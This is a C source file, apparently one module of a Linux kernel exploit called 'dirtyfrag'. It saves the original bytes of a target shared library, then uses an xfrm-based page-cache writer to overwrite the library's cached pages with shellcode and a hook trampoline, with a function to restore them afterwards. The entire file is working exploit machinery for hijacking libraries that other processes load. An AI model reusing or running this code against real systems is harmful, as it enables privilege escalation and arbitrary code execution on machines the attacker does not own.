// SPDX-License-Identifier: GPL-2.0-only
#include "patch_transaction.h"

#include "xfrm_page_cache_writer.h"

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

int dirtyfrag_patch_transaction_begin(struct dirtyfrag_patch_transaction *txn,
                                      const struct dirtyfrag_hook_plan *plan) {
    if (!txn || !plan || plan->padded > DIRTYFRAG_MAX_PATCH_LEN) return -1;
    memset(txn, 0, sizeof(*txn));
    txn->lib = plan->lib;
    txn->tramp_aligned = plan->tramp_aligned;
    txn->shell_off = plan->shell_off;
    txn->shell_len = (uint32_t)plan->padded;

    int fd = open(plan->lib, O_RDONLY);
    if (fd < 0) {
        printf("open %s: %s\n", plan->lib, strerror(errno));
        return -1;
    }
    ssize_t sn = pread(fd, txn->shell_orig, plan->padded, (off_t)plan->shell_off);
    ssize_t tn = pread(fd, txn->tramp_orig, 16, (off_t)plan->tramp_aligned);
    close(fd);
    if (sn != (ssize_t)plan->padded || tn != 16) {
        printf("pread save failed shell=%zd/%zu tramp=%zd/16\n",
               sn, plan->padded, tn);
        return -1;
    }
    txn->valid = 1;
    return 0;
}

int dirtyfrag_patch_transaction_apply(struct dirtyfrag_patch_transaction *txn,
                                      struct xfrm_page_cache_writer *writer,
                                      const struct dirtyfrag_hook_plan *plan,
                                      const uint8_t *payload,
                                      size_t payload_len) {
    if (!txn || !writer || !plan || !payload || !txn->valid) return -1;
    printf("patch: %s <- shellcode (%zu bytes @ 0x%lx)\n",
           txn->lib, payload_len, (long)txn->shell_off);
    int ret = xfrm_page_cache_write(writer, txn->lib, payload, payload_len,
                                    (size_t)txn->shell_off);
    if (ret) {
        printf("shellcode patch failed\n");
        return ret;
    }

    uint8_t blk[16];
    memcpy(blk, txn->tramp_orig, 16);
    memcpy(&blk[plan->tramp_pos], &plan->hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes @ 0x%llx, word +%u)\n",
           txn->lib, (unsigned long long)txn->tramp_aligned, plan->tramp_pos);
    ret = xfrm_page_cache_write(writer, txn->lib, blk, 16,
                                (size_t)txn->tramp_aligned);
    if (ret) printf("trampoline patch failed\n");
    return ret;
}

void dirtyfrag_patch_transaction_restore(struct dirtyfrag_patch_transaction *txn,
                                         struct xfrm_page_cache_writer *writer) {
    if (!txn || !writer || !txn->valid) return;
    printf("cleanup: restoring trampoline in %s\n", txn->lib);
    xfrm_page_cache_write(writer, txn->lib, txn->tramp_orig, 16,
                          (size_t)txn->tramp_aligned);
    printf("cleanup: restoring shellcode in %s\n", txn->lib);
    xfrm_page_cache_write(writer, txn->lib, txn->shell_orig, txn->shell_len,
                          (size_t)txn->shell_off);
}
